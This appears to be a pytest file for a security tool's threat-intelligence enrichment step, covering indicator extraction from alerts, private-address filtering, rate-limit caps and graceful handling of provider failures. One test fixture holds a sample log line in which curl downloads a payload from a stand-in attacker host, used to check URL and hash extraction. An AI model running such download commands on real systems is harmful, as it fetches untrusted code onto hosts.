"""Threat-intelligence enrichment in the investigation graph (issue #105).

Enrichment is advisory context from a third-party network dependency. The
tests below pin the two properties that matter: indicators are selected
sensibly, and *nothing* a provider does can cost the investigation the work
that does not depend on it.
"""

from __future__ import annotations

from datetime import datetime, timezone

import pytest

from src.models.alert import Alert, Severity
from src.orchestration.enrichment import (
    EnrichmentAgent,
    extract_indicators,
    is_public_ip,
)
from src.orchestration.nodes import InvestigationNodes

UTC = timezone.utc


def make_alert(**overrides) -> Alert:
    payload = dict(
        id="alert-ti-1",
        ts=datetime(2024, 3, 14, 9, 0, tzinfo=UTC),
        severity=Severity.HIGH,
        rule_id="5710",
        rule_description="Outbound connection",
        agent_name="web-01",
    )
    payload.update(overrides)
    return Alert(**payload)


class StubResult:
    def __init__(self, indicator: str, verdict: str = "malicious", score: float = 90.0,
                 cache_hit: bool = False) -> None:
        self._payload = {
            "indicator": indicator,
            "indicator_type": "ip",
            "verdict": verdict,
            "score": score,
            "sources": [],
            "cache_hit": cache_hit,
        }

    def model_dump(self, mode: str = "json") -> dict:
        return dict(self._payload)


class StubTIClient:
    def __init__(self, verdict: str = "malicious", score: float = 90.0,
                 fail: Exception | None = None, cache_hit: bool = False) -> None:
        self.verdict, self.score, self.fail, self.cache_hit = verdict, score, fail, cache_hit
        self.queried: list[str] = []

    def _answer(self, indicator: str):
        self.queried.append(indicator)
        if self.fail is not None:
            raise self.fail
        return StubResult(indicator, self.verdict, self.score, self.cache_hit)

    enrich_ip = _answer
    enrich_url = _answer
    enrich_hash = _answer


# --------------------------------------------------------------------------- #
# Indicator selection                                                          #
# --------------------------------------------------------------------------- #


class TestIndicatorSelection:
    @pytest.mark.parametrize("value", ["8.8.8.8", "45.33.32.156", "1.1.1.1"])
    def test_public_addresses_are_enrichable(self, value: str) -> None:
        assert is_public_ip(value) is True

    @pytest.mark.parametrize(
        "value",
        ["10.0.0.5", "192.168.1.1", "172.16.0.1", "127.0.0.1", "169.254.1.1", "0.0.0.0", "::1"],
    )
    def test_internal_addresses_are_not_queried(self, value: str) -> None:
        """Querying RFC1918 space wastes a rate-limit slot and leaks internal
        addressing to a third party."""
        assert is_public_ip(value) is False

    @pytest.mark.parametrize("value", ["not-an-ip", "", "999.999.999.999", "8.8.8"])
    def test_malformed_values_are_rejected(self, value: str) -> None:
        assert is_public_ip(value) is False

    @pytest.mark.parametrize("value", ["203.0.113.5", "198.51.100.7", "192.0.2.1"])
    def test_rfc5737_documentation_ranges_are_not_queried(self, value: str) -> None:
        """TEST-NET addresses cannot route, so no feed knows anything about
        them. Python classifies them as private, and the filter follows.

        Note this means the repository's own synthetic fixtures -- which use
        203.0.113.x -- produce no enrichment. That is correct behaviour on
        demo data, not a gap.
        """
        assert is_public_ip(value) is False

    def test_structured_ip_fields_are_used(self) -> None:
        alert = make_alert(source_ip="45.33.32.156", dest_ip="8.8.8.8")
        assert extract_indicators(alert) == [("ip", "45.33.32.156"), ("ip", "8.8.8.8")]

    def test_private_alert_ips_are_skipped(self) -> None:
        assert extract_indicators(make_alert(source_ip="10.1.1.1", dest_ip="192.168.0.9")) == []

    def test_urls_and_hashes_are_recovered_from_logs(self) -> None:
        digest = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
        alert = make_alert(raw_log=f"curl http://evil.example.com/payload.bin sha256={digest}")

        found = extract_indicators(alert)

        assert ("url", "http://evil.example.com/payload.bin") in found
        assert ("hash", digest) in found

    def test_indicators_are_deduplicated(self) -> None:
        alert = make_alert(source_ip="45.33.32.156", raw_log="connect 45.33.32.156 again 45.33.32.156")
        assert [v for _, v in extract_indicators(alert)].count("45.33.32.156") == 1

    def test_the_indicator_count_is_capped(self) -> None:
        """One noisy log line must not exhaust a provider's rate limit."""
        noisy = " ".join(f"45.33.32.{octet}" for octet in range(1, 60))
        assert len(extract_indicators(make_alert(raw_log=noisy), max_indicators=5)) == 5

    def test_an_alert_with_nothing_lookup_worthy_yields_nothing(self) -> None:
        assert extract_indicators(make_alert()) == []


# --------------------------------------------------------------------------- #
# Agent behaviour                                                              #
# --------------------------------------------------------------------------- #


class TestEnrichmentAgent:
    def test_unconfigured_agent_is_unavailable(self) -> None:
        assert EnrichmentAgent().available is False

    def test_indicators_are_enriched_and_summarised(self) -> None:
        client = StubTIClient(verdict="malicious", score=93.0)
        agent = EnrichmentAgent(ti_client=client)

        enrichment, problems = agent.run(make_alert(source_ip="45.33.32.156"))

        assert problems == []
        assert enrichment["indicator_count"] == 1
        assert enrichment["malicious_count"] == 1
        assert enrichment["max_score"] == 93.0
        assert enrichment["flagged_indicators"] == ["45.33.32.156"]

    def test_benign_indicators_are_not_flagged(self) -> None:
        agent = EnrichmentAgent(ti_client=StubTIClient(verdict="benign", score=0.0))
        enrichment, _ = agent.run(make_alert(source_ip="8.8.8.8"))
        assert enrichment["malicious_count"] == 0
        assert enrichment["flagged_indicators"] == []

    def test_cache_hits_are_reported(self) -> None:
        """Cache effectiveness is the thing that keeps TI within its limits."""
        agent = EnrichmentAgent(ti_client=StubTIClient(cache_hit=True))
        enrichment, _ = agent.run(make_alert(source_ip="45.33.32.156"))
        assert enrichment["cache_hits"] == 1

    def test_a_provider_failure_is_captured_not_raised(self) -> None:
        agent = EnrichmentAgent(ti_client=StubTIClient(fail=RuntimeError("provider down")))

        enrichment, problems = agent.run(make_alert(source_ip="45.33.32.156"))

        assert enrichment == {}
        assert len(problems) == 1
        assert "provider down" in problems[0]

    def test_a_rate_limit_is_captured_not_raised(self) -> None:
        from src.threat_intel.sources import TIRateLimited

        agent = EnrichmentAgent(ti_client=StubTIClient(fail=TIRateLimited("abuseipdb", 30.0)))
        enrichment, problems = agent.run(make_alert(source_ip="45.33.32.156"))

        assert enrichment == {}
        assert "TIRateLimited" in problems[0]

    def test_one_failing_indicator_does_not_discard_the_others(self) -> None:
        class FlakyClient(StubTIClient):
            def _answer(self, indicator: str):  # type: ignore[override]
                self.queried.append(indicator)
                if indicator == "45.33.32.156":
                    raise RuntimeError("timeout")
                return StubResult(indicator, "malicious", 80.0)

            enrich_ip = _answer
            enrich_url = _answer
            enrich_hash = _answer

        agent = EnrichmentAgent(ti_client=FlakyClient())
        enrichment, problems = agent.run(make_alert(source_ip="45.33.32.156", dest_ip="8.8.8.8"))

        assert enrichment["indicator_count"] == 1
        assert enrichment["flagged_indicators"] == ["8.8.8.8"]
        assert len(problems) == 1


# --------------------------------------------------------------------------- #
# The graph node                                                               #
# --------------------------------------------------------------------------- #


class TestEnrichNode:
    def _nodes(self, ti_client=None) -> InvestigationNodes:
        nodes = InvestigationNodes.__new__(InvestigationNodes)
        nodes.enrichment_agent = EnrichmentAgent(ti_client=ti_client)
        return nodes

    def _state(self, **overrides):
        return {"alert": make_alert(**overrides).model_dump(mode="json")}

    def test_enrichment_is_attached_to_the_investigation_state(self) -> None:
        result = self._nodes(StubTIClient()).enrich(self._state(source_ip="45.33.32.156"))

        assert "enrichment" in result
        assert result["enrichment"]["flagged_indicators"] == ["45.33.32.156"]
        assert result["timings"][0]["status"] == "ok"

    def test_no_client_is_an_explicit_skip(self) -> None:
        result = self._nodes().enrich(self._state(source_ip="45.33.32.156"))

        assert result["timings"][0]["status"] == "skipped"
        assert result["skipped"] == ["enrich: no threat-intel client configured"]
        assert "errors" not in result

    def test_an_alert_without_indicators_is_skipped_with_a_reason(self) -> None:
        result = self._nodes(StubTIClient()).enrich(self._state())

        assert result["timings"][0]["status"] == "skipped"
        assert "no enrichable indicators" in result["timings"][0]["detail"]

    def test_a_provider_outage_never_fails_the_investigation(self) -> None:
        """The acceptance criterion: failed external enrichment must not
        prevent the core investigation from running."""
        result = self._nodes(StubTIClient(fail=RuntimeError("connection refused"))).enrich(
            self._state(source_ip="45.33.32.156")
        )

        assert "errors" not in result, "a TI outage must not be recorded as an investigation error"
        assert result["timings"][0]["status"] == "skipped"
        assert "connection refused" in result["timings"][0]["detail"]
